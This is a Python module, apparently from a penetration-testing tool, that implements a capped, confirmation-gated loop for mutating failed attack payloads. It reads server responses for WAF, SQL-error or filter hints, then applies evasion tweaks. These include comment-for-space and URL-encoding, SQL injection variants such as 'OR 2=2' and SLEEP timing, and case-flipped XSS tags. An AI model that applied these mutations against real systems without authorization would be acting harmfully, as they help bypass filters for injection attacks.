"""Adaptive exploit refine loop (N26).

After a failed recipe, CONFIRM-gated payload mutation from response oracles
(Deadend-style). Capped attempts; parsers always see full stdout; U1 honesty;
never weaken ALWAYS_BLOCK.

Rails:
- CONFIRM / CONFIRM ALL required for active refine
- Cap mutations (default 3)
- Label unconfirmed hypotheses
- NEVER invent ALWAYS_BLOCK bypasses
"""

from __future__ import annotations

import os
import re
from dataclasses import dataclass, field
from typing import Any, Callable, Sequence

DEFAULT_MAX_REFINES = 3

# Response oracle hints that suggest a productive mutation direction.
_ORACLE_HINTS: tuple[tuple[str, str], ...] = (
    (r"(?i)waf|blocked|forbidden|not acceptable", "encoding"),
    (r"(?i)syntax\s+error|error\s+in\s+your\s+sql|mysql|sqlite|odbc|unclosed quotation", "sqli_mutate"),
    (r"(?i)invalid\s+token|csrf|xsrf", "csrf_token"),
    (r"(?i)filtered|sanitize|htmlspecialchars|escaped", "xss_mutate"),
    (r"(?i)timeout|timed?\s*out|sleep", "blind_timing"),
    (r"(?i)403|401|access denied", "auth_bypass_header"),
)

_ENCODING_MUTATIONS = (
    lambda p: p.replace(" ", "/**/"),
    lambda p: p.replace("'", "%27"),
    lambda p: p.replace("<", "%3C").replace(">", "%3E"),
    lambda p: p[::-1][::-1],  # identity noop kept for stability
)
_SQLI_MUTATIONS = (
    lambda p: p.replace("OR 1=1", "OR 2=2"),
    lambda p: p.replace("'", "''"),
    lambda p: p + "-- -",
    lambda p: p.replace(" ", "+"),
)
_XSS_MUTATIONS = (
    lambda p: p.replace("<script>", "<ScrIpt>"),
    lambda p: p.replace("onerror", "oNeRrOr"),
    lambda p: p.replace("<", "<<"),
)


@dataclass
class RefineAttempt:
    """One capped refine mutation."""

    attempt: int
    original_payload: str
    mutated_payload: str
    strategy: str
    hypothesis_labeled: bool = True
    note: str = ""


@dataclass
class RefineResult:
    """Outcome of adaptive refine (never silent Access)."""

    tag: str
    proven: bool
    access: bool
    note: str
    attempts: list[RefineAttempt] = field(default_factory=list)
    stopped_reason: str = ""


def max_refines() -> int:
    """N26 refine cap. N30 cheap attack profile forces effective ``BLAZAR_REFINE_MAX=1``."""
    try:
        from blazar_core.runtime import resolve_attack_profile

        if resolve_attack_profile() == "cheap":
            return 1
    except Exception:  # noqa: BLE001 — fail-open to env/default
        pass
    raw = str(os.environ.get("BLAZAR_REFINE_MAX", "") or "").strip()
    if raw.isdigit():
        return max(1, min(10, int(raw)))
    return DEFAULT_MAX_REFINES


def detect_refine_strategy(stdout: str, stderr: str = "") -> str:
    """Pick mutation strategy from full tool stdout/stderr (never truncated first)."""
    blob = f"{stdout or ''}\n{stderr or ''}"
    for pattern, strategy in _ORACLE_HINTS:
        if re.search(pattern, blob):
            return strategy
    return "generic"


def mutate_payload(payload: str, strategy: str, attempt: int) -> str:
    """Apply one strategy mutation; always returns a string."""
    p = payload or ""
    idx = max(0, attempt - 1)
    if strategy == "encoding":
        fns = _ENCODING_MUTATIONS
    elif strategy == "sqli_mutate":
        fns = _SQLI_MUTATIONS
    elif strategy == "xss_mutate":
        fns = _XSS_MUTATIONS
    elif strategy == "auth_bypass_header":
        # Header-style hint encoded into payload marker (operator CONFIRM).
        return f"{p}/*n26-auth-header-attempt-{attempt}*/"
    elif strategy == "csrf_token":
        return p  # cannot invent tokens — operator must supply
    elif strategy == "blind_timing":
        return p.replace("1", "1 AND SLEEP(0)") if "SLEEP" not in p.upper() else p
    else:
        fns = _ENCODING_MUTATIONS
    fn = fns[idx % len(fns)]
    try:
        return fn(p)
    except Exception:  # noqa: BLE001
        return p


def refine_after_failure(
    *,
    original_payload: str,
    stdout: str,
    stderr: str = "",
    max_attempts: int | None = None,
    confirm: bool = False,
    always_block_check: Callable[[str], bool] | None = None,
) -> RefineResult:
    """CONFIRM-gated refine loop. Returns hypotheses — never silent Access.

    ``stdout``/``stderr`` must be the **full** tool output (parsers run first
    elsewhere; this module also sees full text).
    """
    if not confirm:
        return RefineResult(
            tag="refine_blocked",
            proven=False,
            access=False,
            note="adaptive_refine refused — CONFIRM required (no YOLO)",
            stopped_reason="no_confirm",
        )
    cap = max_attempts if max_attempts is not None else max_refines()
    strategy = detect_refine_strategy(stdout, stderr)
    attempts: list[RefineAttempt] = []
    payload = original_payload
    for i in range(1, cap + 1):
        mutated = mutate_payload(payload, strategy, i)
        if always_block_check and always_block_check(mutated):
            return RefineResult(
                tag="refine_blocked",
                proven=False,
                access=False,
                note=(
                    "adaptive_refine refused — mutation hits ALWAYS_BLOCK "
                    "(never weaken operator-box protect)"
                ),
                attempts=attempts,
                stopped_reason="always_block",
            )
        attempts.append(
            RefineAttempt(
                attempt=i,
                original_payload=payload,
                mutated_payload=mutated,
                strategy=strategy,
                hypothesis_labeled=True,
                note=f"hypothesis-labeled refine {strategy} attempt {i}/{cap}",
            )
        )
        payload = mutated
    return RefineResult(
        tag="refine_candidate",
        proven=False,
        access=False,
        note=(
            f"refine_candidate strategy={strategy} attempts={len(attempts)} "
            f"(hypothesis-labeled; signal≠Access until U1 oracle)"
        ),
        attempts=attempts,
        stopped_reason="cap_reached",
    )


def stamp_refine_result(
    session: Any,
    result: RefineResult,
    *,
    upsert_finding_fn: Callable[..., Any] | None = None,
) -> None:
    if not upsert_finding_fn:
        return
    upsert_finding_fn(
        session,
        tag=result.tag,
        source="n26_adaptive_refine",
        note=result.note,
    )


def n26_hud_counters(session: Any, tags_raw: set[str]) -> dict[str, Any]:
    return {
        "refine_candidate": "refine_candidate" in tags_raw,
        "refine_blocked": "refine_blocked" in tags_raw,
        "max_refines": max_refines(),
        "access_from_refine_alone": False,
    }


__all__ = [
    "RefineAttempt",
    "RefineResult",
    "detect_refine_strategy",
    "max_refines",
    "mutate_payload",
    "n26_hud_counters",
    "refine_after_failure",
    "stamp_refine_result",
]
